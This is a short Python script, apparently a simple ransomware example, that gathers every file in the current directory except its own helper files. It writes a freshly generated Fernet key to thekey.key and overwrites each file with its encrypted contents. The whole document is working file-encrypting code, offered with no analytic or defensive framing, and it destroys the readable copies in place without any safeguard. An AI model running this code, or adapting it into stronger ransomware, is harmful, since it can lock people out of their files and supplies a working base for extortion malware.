import os
from cryptography.fernet import Fernet

files=[]

for file in os.listdir():
    if(file=="encrypt.py" or file=="thekey.key" or file=="decrypt.py"):# store the file-names in a array
        continue
    if(os.path.isfile(file)):
        files.append(file)
        
print(files)

key=Fernet.generate_key() # generates the key

with open("thekey.key","wb") as thekey:
    thekey.write(key) # saves the key in a file
    
for file in files:
    with open(file,"rb") as thefile:
        content=thefile.read()
    content_encrypted=Fernet(key).encrypt(content) # encrypt each file data and saves it in a variable
    with open(file,"wb") as thefile:
        thefile.write(content_encrypted) # saves the encrypted data in the file